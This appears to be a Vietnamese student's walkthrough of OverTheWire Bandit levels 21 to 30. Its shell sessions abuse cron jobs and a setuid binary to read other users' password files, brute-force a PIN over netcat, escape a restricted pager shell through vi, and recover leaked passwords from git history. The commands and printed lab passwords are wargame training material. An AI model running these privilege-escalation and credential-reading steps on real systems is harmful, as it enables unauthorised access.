# Week 3: Bandit Level 21–30

## Bandit Level 21

Di chuyển vào trong đường dẫn tuyệt đối được gợi ý ở đề và liệt kê danh sách file

```console
bandit21@bandit:~$ cd /etc/cron.d/
bandit21@bandit:/etc/cron.d$ ls -la
total 56
drwxr-xr-x   2 root root  4096 Oct 26 15:53 .
drwxr-xr-x 128 root root 12288 Dec  7 11:02 ..
-rw-r--r--   1 root root   102 Nov  5  2025 .placeholder
-r--r-----   1 root root    47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r--   1 root root   127 Oct 26 15:53 clean_tmp
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit22
-rw-r--r--   1 root root   122 Oct 25 13:37 cronjob_bandit23
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit24
-rw-r--r--   1 root root   188 Feb 13  2026 e2scrub_all
-r--r-----   1 root root    48 Oct 25 13:39 leviathan5_cleanup
-rw-------   1 root root   138 Oct 25 13:39 manpage3_resetpw_job
-rwx------   1 root root    52 Oct 25 13:41 otw-tmp-dir
```

File cronjob\_bandit22: Công việc liên quan đến bandit22 được chạy tự động bởi cron

```console
bandit21@bandit:/etc/cron.d$ cat cronjob_bandit22
@reboot bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
* * * * * bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
```

**Giải thích:**

- `@reboot`: chạy một lần khi cron khởi động, thường là khi bật máy
- `* * * * *`: chạy mỗi phút (Phút -> Giờ -> Ngày -> Tháng -> Thứ)
- `bandit22`: lệnh chạy với quyền người dùng bandit22
- `/usr/bin/cronjob_bandit22.sh`: script được thực thi khi chạy
- `&> /dev/null`: khi ghi dữ liệu vào thì không hiện ra cũng không gây lỗi

Đọc tiếp đường dẫn tuyệt đối đang được chạy xem cron chạy tự động những gì

```console
bandit21@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit22.sh
#!/bin/bash
chmod 644 /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
cat /etc/bandit_pass/bandit22 > /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
```

Những gì đọc được ở /etc/bandit\_pass/bandit22 đều được ghi chép lại trong 1 tệp khác /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv

```console
bandit21@bandit:/etc/cron.d$ cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz
```

## Bandit Level 22

Di chuyển đến đường dẫn tuyệt đối và liệt kê danh sách file

```console
bandit22@bandit:~$ cd /etc/cron.d
bandit22@bandit:/etc/cron.d$ ls -la
total 56
drwxr-xr-x   2 root root  4096 Oct 26 15:53 .
drwxr-xr-x 128 root root 12288 Dec  7 11:02 ..
-rw-r--r--   1 root root   102 Nov  5  2025 .placeholder
-r--r-----   1 root root    47 Oct 25 13:37 behemoth4_cleanup
-rw-r--r--   1 root root   127 Oct 26 15:53 clean_tmp
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit22
-rw-r--r--   1 root root   122 Oct 25 13:37 cronjob_bandit23
-rw-r--r--   1 root root   120 Oct 25 13:37 cronjob_bandit24
-rw-r--r--   1 root root   188 Feb 13  2026 e2scrub_all
-r--r-----   1 root root    48 Oct 25 13:39 leviathan5_cleanup
-rw-------   1 root root   138 Oct 25 13:39 manpage3_resetpw_job
-rwx------   1 root root    52 Oct 25 13:41 otw-tmp-dir
```

Đọc nội dung file sẽ được cron chạy tự động và liên quan đến bandit23

```console
bandit22@bandit:/etc/cron.d$ cat cronjob_bandit23
@reboot bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
* * * * * bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
```

Đọc shell script xem khi cron chạy tự động sẽ chạy như thế nào, theo thứ tự nào

```console
bandit22@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit23.sh
#!/bin/bash

myname=$(whoami)
mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)

echo "Copying passwordfile /etc/bandit_pass/$myname to /tmp/$mytarget"

cat /etc/bandit_pass/$myname > /tmp/$mytarget
```

Vì password liên quan đến bandit23

→ myname = bandit23 -> mytarget -> cat /tmp/$mytarget

```console
bandit22@bandit:/etc/cron.d$ echo I am user bandit23 | md5sum | cut -d ' ' -f 1
8ca319486bfbbc3663ea0fbe81326349
bandit22@bandit:/etc/cron.d$ echo "Copying passwordfile /etc/bandit_pass/bandit23 to /tmp/8ca319486bfbbc3663ea0fbe81326349
bandit22@bandit:/etc/cron.d$ cat /tmp/8ca319486bfbbc3663ea0fbe81326349
gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw
```

## Bandit Level 23

Đọc file cronjob\_bandit24 để biết lệnh shell là gì

```console
bandit23@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
```

**Chú thích:**

- `#!/bin/bash`: báo cho hệ thống sử dụng bash để chạy chương trình
- `shopt -s nullglob`: nếu không có file nào khớp điều kiện trong vòng lặp for (thư mục rỗng) thì vòng lặp sẽ được bỏ qua và không báo lỗi
- `myname=$(whoami)`: chạy lệnh whoami và lưu vào biến myname
- `cd /var/spool/"$myname"/foo || exit `: di chuyển vào /var/spool/"$myname"/foo, nếu không có sẽ exit và không tiếp tục chạy lệnh
- `echo "Executing and deleting all scripts in /var/spool/$myname/foo:"`: in ra thông báo
- `for i in * .*;`: vòng lặp for chạy từ thư mục thường (\*) đến các thư mục ẩn (.\*)
- `do`
- `if [ "$i" != "." ] && [ "$i" != ".." ];`: nếu thư mục nằm đúng trong thư mục hiện tại (.) và thư mục cha (..)
- `then`
- `echo "Handling $i"`: in ra file đang được xử lý
- `owner="$(stat --format "%U" "./$i")"`: gán username vào biến owner
- `if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then`: kiểm tra username và có phải file thường không
- `timeout -s 9 60 "./$i"`: chạy file với thời gian tối đa 60s, quá hạn sẽ trả về tín hiệu số 9 (buộc dừng)
- `fi`
- `rm -rf "./$i"`: luôn xóa file dù file có được chạy hay không
- `fi`

Vì không thể đọc trực tiếp password của bandit24 do không có quyền, chỉ có file cron có quyền đọc tạm thời trong /var/spool/"$myname"/foo

→ Cần tạo 1 file .sh bởi user bandit23, viết lệnh đọc password của bandit24 và ghi ra file mà bandit23 đọc được

→ copy script vào /var/spool/"$myname"/foo để cron chạy tạm thời

→ Sau khi cron chạy xong, password sẽ được ghi vào file bandit23 có thể đọc được

```console
bandit23@bandit:/$ mkdir /tmp/folder
bandit23@bandit:/$ cd /tmp/folder
bandit23@bandit:/tmp/folder$ touch script.sh
bandit23@bandit:/tmp/folder$ cat > script.sh << 'EOF'
> #!/bin/bash
> cat /etc/bandit_pass/bandit24 > /tmp/folder/script.sh
> EOF
bandit23@bandit:/tmp/folder$ chmod 777 script.sh
bandit23@bandit:/tmp/folder$ cat script.sh
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/folder/script.sh
bandit23@bandit:/tmp/folder$ chmod +x script.sh
```

Đợi khoảng 60s để cron chạy tự động, kiểm tra xem còn file trong /var/spool/"$myname"/foo không?

Nếu còn -> cron chưa chạy

Báo không tồn tại -> cron đã chạy và có thể đọc file bởi bandit23

```console
bandit23@bandit:/etc/cron.d$ ls -la /var/spool/bandit24/foo/script.sh
ls: cannot access '/var/spool/bandit24/foo/script.sh': No such file or directory
bandit23@bandit:/etc/cron.d$ cat /tmp/folder/script.sh
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv
```

## Bandit Level 24

Vì đây là một bài tấn công brute-force, từ 0000 -> 9999 nên nếu nhập từng pin code sẽ tốn thời nhiều thời gian

→ Cần tạo một file chứa password24 và lần lượt 0000 -> 9999

→ Khi cho chạy và kiểm tra sẽ chỉ kiểm tra 1 lần gồm password và 1 file gồm pin code 0000 -> 9999

Tạo file chưa 10000 pin code

```console
bandit24@bandit:/tmp$ mktemp
/tmp/tmp.Mgu80t1Liq
bandit24@bandit:/tmp$ mv /tmp/tmp.Mgu80t1Liq /tmp/script.sh
bandit24@bandit:/tmp$ cat > script.sh << 'EOF'
>  #!/bin/bash
for i in $(seq -w 0000 9999); do
   echo "hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv $i"
done > pin_code.txt
EOF
bandit24@bandit:/tmp$ bash script.sh
```

Kết nối vào cổng 30002 và chạy pin code, loại bỏ các dòng Wrong do không thỏa mãn pin code

```console
bandit24@bandit:/tmp$ nc localhost 30002 < pin_code.txt > password.txt
bandit24@bandit:/tmp$ grep -v "Wrong" /tmp/password.txt
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
Correct!
The password of user bandit25 is SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P
```

## Bandit Level 25

/etc/passwd: nơi lưu thông tin của toàn bộ tài khoản

→ sử dụng grep để lọc ra những từ liên quan đến bandit26

```console
bandit25@bandit:~$ grep bandit26 /etc/passwd
bandit26:x:11026:11026:bandit level 26:/home/bandit26:/usr/bin/showtext
```

- `bandit26`: tên đăng nhập
- `x`: mật khẩu đã bị mã hóa
- `11026`: UID (mã người dùng)
- `11026`: GID (mã nhóm chính)
- `bandit level 26`: mô tả tài khoản
- `/home/bandit26`: thư mục home
- `/usr/bin/showtext`: chương trình chạy shell khi đăng nhập

Đọc nội dung /usr/bin/showtext xem có nội dung gì liên quan đến shell (theo gợi ý đề bài)

```console
bandit25@bandit:~$ cat /usr/bin/showtext
#!/bin/sh

export TERM=linux

exec more ~/text.txt
exit 0
```

→ Chạy script bằng sh chứ không phải bash như các bandit trước

→ Dùng more hiển thị file text.txt, khi chạy hết file sẽ tự động đóng

Tải file private key về máy

```console
┌──(kali㉿kali)-[~]
└─$ scp -P 2220 bandit25@bandit.labs.overthewire.org:bandit26.sshkey .
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|

                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit25@bandit.labs.overthewire.org's password:
bandit26.sshkey
```

Vì more sẽ chạy hết file text.txt với màn hình lớn

→ Cần thu nhỏ màn hình để file text.txt không thể chạy hết bởi more -> Can thiệp bằng lệnh vi để đổi shell trong lúc chạy text.txt

```console
┌──(kali㉿kali)-[~]
└─$ ssh -i bandit26.sshkey bandit26@bandit.labs.overthewire.org -p 2220
  _                     _ _ _
  _                     _ _ _   ___   __
 | |                   | (_) | |__ \ / /
@@@
:shell
bandit26@bandit:~$
```

Khi dừng more, nhập v để can thiệp vi, nhập :set shell /bin/bash để đổi shell sang chạy bằng bash,

nhập :shell để tiếp tục chạy shell cho chương trình

## Bandit Level 26

Liệt kê danh sách file

```console
bandit26@bandit:~$ ls -la
total 44
drwxr-xr-x   3 root     root      4096 Oct 25 13:37 .
drwxr-xr-x 150 root     root      4096 Oct 25 13:40 ..
-rw-r--r--   1 root     root       220 Feb 13  2026 .bash_logout
-rw-r--r--   1 root     root      3851 Oct 25 13:21 .bashrc
-rw-r--r--   1 root     root       807 Feb 13  2026 .profile
drwxr-xr-x   2 root     root      4096 Oct 25 13:37 .ssh
-rwsr-x---   1 bandit27 bandit26 14880 Oct 25 13:37 bandit27-do
-rw-r-----   1 bandit26 bandit26   258 Oct 25 13:37 text.txt
```

Có 1 file setuid chạy bằng quyền của bandit27 -> Mượn quyền bandit27 để đọc file password

```console
bandit26@bandit:~$ ./bandit27-do cat /etc/bandit_pass/bandit27
STJLJBRRphMxKB392CT4iOr5CbzPU9ER
```

Setuid bit: là một bit đặc biệt, khi chạy file sẽ chạy bằng quyền của người sở hữu chứ không chạy bằng quyền của người chạy

## Bandit Level 27

Trong đề có đưa ra 1 đường dẫn repo của Github -> Tạo clone, password là password bandit27

```console
┌──(kali㉿kali)-[~]
└─$ git clone ssh://bandit27-git@bandit.labs.overthewire.org:2220/home/bandit27-git/repo
Cloning into 'repo'...
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|

                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit27-git@bandit.labs.overthewire.org's password:
remote: Enumerating objects: 3, done.
remote: Counting objects: 100% (3/3), done.
remote: Compressing objects: 100% (2/2), done.
remote: Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
Receiving objects: 100% (3/3), done.
┌──(kali㉿kali)-[~]
└─$ cd repo

┌──(kali㉿kali)-[~/repo]
└─$ ls
README

┌──(kali㉿kali)-[~/repo]
└─$ cat README
The password to the next level is: y8Yd2ssKcpHpud7UvOSOxwamRMzIGIeQ
```

## Bandit Level 28

Tương tự bandit27, tạo clone repo

Khi đọc README.md thấy mật khẩu đã bị ẩn

Kiểm tra commit

```console
┌──(kali㉿kali)-[~/repo/repo]
└─$ git log
commit eaed9252bd8c2784382d3499ea2167277fc17472 (HEAD -> master, origin/master, origin/HEAD)
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    fix info leak

commit 26663cf19bf4014c5f9dc845b9e8feef90a84660
Author: Morla Porla <morla@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    add missing data

commit 40f82538831252cec29b2d3d22ec5774369a9325
Author: Ben Dover <noone@overthewire.org>
Date:   Sun Oct 25 13:37:26 2026 +0000

    initial commit of README.md
```

Đọc nội dung commit và thấy "add missing data" (thêm dữ liệu còn thiếu) -> Chuyển sang commit đấy để kiểm tra -> Đọc lại file README.md

```console
┌──(kali㉿kali)-[~/repo/repo]
└─$ git checkout 26663cf19bf4014c5f9dc845b9e8feef90a84660
Note: switching to '26663cf19bf4014c5f9dc845b9e8feef90a84660'.

You are in 'detached HEAD' state. You can look around, make experimental
changes and commit them, and you can discard any commits you make in this
state without impacting any branches by switching back to a branch.

If you want to create a new branch to retain commits you create, you may
do so (now or later) by using -c with the switch command. Example:

  git switch -c <new-branch-name>

Or undo this operation with:

  git switch -

Turn off this advice by setting config variable advice.detachedHead to false

HEAD is now at 26663cf add missing data

┌──(kali㉿kali)-[~/repo/repo]
└─$ cat README.md
# Bandit Notes
Some notes for level29 of bandit.

## credentials

- username: bandit29
- password: Em7eGtqaMySwNFjCpwzzHhLhospOcdt0
```

## Bandit Level 29

Tương tự, tạo clone repo

Kiểm tra các nhánh có trong repo

```console
┌──(kali㉿kali)-[~/repo/repo29]
└─$ git branch -a
* master
  remotes/origin/HEAD -> origin/master
  remotes/origin/dev
  remotes/origin/master
  remotes/origin/sploits-dev
```

Lần lượt kiểm tra các nhánh và đọc file trong nhánh

```console
┌──(kali㉿kali)-[~/repo/repo29]
└─$ git checkout remotes/origin/dev
Note: switching to 'remotes/origin/dev'.

You are in 'detached HEAD' state. You can look around, make experimental
changes and commit them, and you can discard any commits you make in this
state without impacting any branches by switching back to a branch.

If you want to create a new branch to retain commits you create, you may
do so (now or later) by using -c with the switch command. Example:

  git switch -c <new-branch-name>

Or undo this operation with:

  git switch -

Turn off this advice by setting config variable advice.detachedHead to false

HEAD is now at 6a3b865 add data needed for development

┌──(kali㉿kali)-[~/repo/repo29]
└─$ ls
code  README.md

┌──(kali㉿kali)-[~/repo/repo29]
└─$ cat README.md
# Bandit Notes
Some notes for bandit30 of bandit.

## credentials

- username: bandit30
- password: jq9Dfg2rXsfYsWMgFuKlXhphjdH7USgX
```

## Bandit Level 30

Tạo git clone, đọc file README.md

```console
┌──(kali㉿kali)-[~/repo30]
└─$ cat README.md
just an epmty file... muahaha
```

Liệt kê các tag bằng lệnh git tag -> Xem nội dung các tag bằng lệnh git show

```console
┌──(kali㉿kali)-[~/repo30]
└─$ git tag
secret

┌──(kali㉿kali)-[~/repo30]
└─$ git show secret
82NkymblpGBYmIXG6ZQ8YldBYstH
```

## Câu hỏi: Tại sao setuid và cronjob lại là điểm yếu bảo mật?

Vì setuid và cronjob đều cho người chạy có thể thực thi với đặc quyền cao hơn như tác động vào mã

mà người có đặc quyền thấp chỉ có thể đọc

setuid: người chạy có thể can thiệp vào mã với đặc quyền người sở hữu

cronjob: người chạy có thể can thiệp vào những thứ mà cron chạy tự động

